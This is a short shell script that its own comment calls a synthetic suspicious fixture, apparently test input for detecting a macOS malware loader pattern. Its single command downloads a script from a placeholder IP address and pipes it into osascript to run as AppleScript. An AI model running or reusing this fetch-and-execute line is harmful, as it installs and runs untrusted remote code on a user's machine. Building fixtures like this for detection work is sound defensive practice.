#!/bin/sh
# Synthetic suspicious fixture: a download piped straight into osascript,
# which runs it as AppleScript (the Mac.c loader shape, §5.2).
curl -s "http://198.51.100.77/api/download/applescript?tag=release" | osascript
